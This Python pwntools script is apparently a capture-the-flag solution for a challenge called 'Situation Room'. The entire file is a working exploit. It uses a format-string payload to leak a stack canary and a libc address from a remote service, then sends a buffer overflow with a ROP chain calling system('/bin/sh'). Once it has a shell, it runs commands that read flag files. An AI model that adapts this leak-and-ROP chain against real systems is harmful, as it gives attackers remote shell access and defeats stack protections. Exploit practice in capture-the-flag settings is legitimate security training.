#!/usr/bin/env python3
"""Situation Room retry: capture raw output, no premature recvuntil."""
import re
import sys
import time

from pwn import context, ELF, ROP, remote, p64

context.log_level = "error"
context.arch = "amd64"
HOST, PORT = "bore.pub", 40021
l = ELF("/tmp/libc.so.6", checksec=False)
SYSTEM = l.symbols["system"]
BINSH = next(l.search(b"/bin/sh\x00"))
POPRDI = ROP(l).find_gadget(["pop rdi", "ret"]).address
RET = ROP(l).find_gadget(["ret"]).address
SCM = 0x2a1ca

p = remote(HOST, PORT)
p.recvuntil(b"Officer ID: ")
p.send(b"|%23$p|%24$p|%25$p|" + b"\x00")
p.recvuntil(b"Access log entry for: ")
line = p.recvuntil(b"Authority:")
parts = line.split(b"|")
vals = [int(x, 16) for x in parts[1:4]]
canary, savedrbp, retaddr = vals
print(f"canary={canary:#x} savedrbp={savedrbp:#x} ret={retaddr:#x}")
libc = retaddr - SCM
print(f"libc={libc:#x}  system={libc+SYSTEM:#x}  binsh={libc+BINSH:#x}")

p.recvuntil(b"Transmit orders: ")
payload = b"A" * 0x48 + p64(canary) + p64(0)
payload += p64(libc + RET) + p64(libc + POPRDI) + p64(libc + BINSH) + p64(libc + SYSTEM)
p.send(payload)

time.sleep(1.0)
p.sendline(b"echo MARK_START; id; cat /flag* flag* /home/*/flag* /app/flag* 2>/dev/null; echo MARK_END")
time.sleep(1.5)
try:
    out = p.recvall(timeout=6)
except Exception as e:
    out = b""
    print("recv:", e)
print("=== RAW ===")
print(out.decode("utf-8", "replace"))
m = re.search(rb"zensectf\{[^}]*\}", out)
print("FLAG:", m.group(0).decode() if m else "none")
